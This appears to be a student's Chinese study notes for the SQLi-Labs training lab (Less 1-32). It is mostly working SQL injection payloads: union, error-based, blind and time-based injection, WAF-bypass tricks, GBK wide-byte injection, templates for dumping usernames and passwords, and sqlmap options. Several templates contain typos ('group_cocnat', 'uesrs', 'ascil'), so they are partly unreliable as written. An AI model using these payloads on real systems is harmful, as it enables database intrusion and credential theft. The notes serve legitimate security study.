# SQLi-Labs-Notes
Personal notes and payloads for SQLi-Labs 1-32
# 🛡️ SQLi-Labs 通关笔记 (Less 1-32)

> 环境：PHP + MySQL  
> 时间：2026.04  
> 范围：Less-1 至 Less-32 手工注入记录

---

## 1. 联合查询注入

### Less-1 单引号字符型
- 闭合：`?id=1'` 报错 `''1'' LIMIT 0,1'`
- 列数：`order by 3` 正常，4 报错
- Payload：`?id=-1' union select 1,2,database()--+`

### Less-2 数字型
- 闭合：无需引号，`?id=1` 正常
- Payload：`?id=-1 union select 1,2,database()`

### Less-3 单引号+括号
- 闭合：`?id=1')` 正常
- Payload：`?id=-1') union select 1,2,database()--+`

### Less-4 双引号+括号
- 闭合：`?id=1")` 正常
- Payload：`?id=-1") union select 1,2,database()--+`

---

## 2. 报错注入

### Less-5 / Less-6 布尔盲注转报错
- 可用报错函数直接带出数据
- 模版：`?id=1' and updatexml(1,concat(0x7e,database(),0x7e),1)--+`

### Less-12 双引号+括号报错
- 闭合：`?id=1")`
- Payload：`?id=1") and updatexml(1,concat(0x7e,database(),0x7e),1)--+`

### Less-17 密码更新处报错
- 注入点在 Password 字段
- Payload：`admin' and updatexml(1,concat(0x7e,database(),0x7e),1)#`

---

## 3. 盲注

### Less-8 布尔盲注
- 判断依据：`You are in` 出现与否
- 判断长度：`?id=1' and length(database())=8--+`
- 猜解字符：`?id=1' and substr(database(),1,1)='s'--+`

### Less-9 / Less-10 时间盲注
- 无论输入什么页面都不变
- 延时判断：`?id=1' and if(length(database())=8,sleep(5),0)--+`

---

## 4. WAF 绕过专题

### Less-23 注释符过滤
- `#` 和 `--+` 被过滤
- 解决：用 `and '1'='1 闭合
- Payload：`?id=-1' union select 1,2,database() and '1'='1`

### Less-25 AND/OR 过滤
- 过滤 `and` 和 `or`
- 绕过：双写 `anandd`、`oorr` 或用 `&&`、`||`
- Payload：`?id=-1' oorr 1=1--+`

### Less-26 空格/注释/关键字联合绞杀
- 空格、`/**/`、`and`、`or`、`#` 全过滤
- 解决：`%a0` 替代空格，`()` 替代注释闭合
- Payload：`?id=1'%a0union%a0select%a01,2,3%a0and('1'='1`

### Less-27 SELECT/UNION 过滤
- 过滤 `select`、`union`
- 绕过：大小写混写 `sElEcT`，双写 `ununionion`
- Payload：`?id=-1' uniOn sEleCt 1,2,database()--+`

---

## 5. 宽字节注入

### Less-32 GBK 宽字节
- 障碍：`addslashes()` 给单引号加反斜杠转义 `\'`
- 原理：`%df` 与 `%5c`（反斜杠）组合成汉字 `運`，吃掉转义符
- Payload：`?id=-1%df' union select 1,2,database()--+`

---

## 6. 通用 Payload 速查

### 联合查询完整流程

查库：?id=-1' union select 1,2,group_concat(schema_name) from information_schema.schemata--+
查表：?id=-1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema=database()--+
查列：?id=-1' union select 1,2,group_concat(column_name) from information_schema.columns where table_name='users'--+
查数据：?id=-1' union select 1,2,group_concat(username,':',password) from users--+

### 报错注入通用模版

查库: ?id=1' and extractvalue(1,concat(0x7e,database())) --+
查表名: ?id=1' and extractvalue(1,concat(0x7e,(select group_cocnat(table_name) from information_schema.tables where table_schema='security'))) --+
查字段: ?id=1' and extractvalue(1,concat(0x7e,(select group_cocnat(column_name) from information_schema.columns where table_name='users' and table_schema='security'))) --+
查帐号密码: ?id=1'and extractvalue(1,concat(0x7e,(select group_concat(username,0x7e,password) from uesrs))) --+

###**通用二分法盲注模板**

猜测数据库名： admin' or ascil(substr(database(),1,1))>...  --+ #"..."代表ASCII中某一数值
猜表名：admin' or ascii(substr((select table_name from information_schema.tables where table_schema=database() limit 0,1),1,1))>... --+ #limit0,1=取第一个表....
猜表的数量: admin' or (select count(table_name) from information_sschema.tables where table_schema=database())=..
猜字段：admin' or ascii(substr((select column_name from information_schema.columns where table_schema=database() and table_name='users' limit 0,1),1,1))>... --+
猜数据； admin' or ascii(substr((select username from users limit 0,1),1,1))>.. #

###**sqlmap简单用法**

cmd->D:->d:/sqlmap
公示:1.查什么:  --dbs 查数据库
              --tables 查表
              --columns 查字段
              --dump 查数据
    2.指定谁：  -D security 指定数据库
               -T users 指定表
               -C username,password 指定字段
    3.怎么查 -r 1.txx  加载post请求包
             --batch 自动确定
             --prefix "闭合符"  手动指定sql闭合符号
             --threads 10  多线程加速
             --technique B 指定用布尔盲注
             --risk 1/2/3  选择风险水平
             --level 1/2/3/4/5 选择等级水平
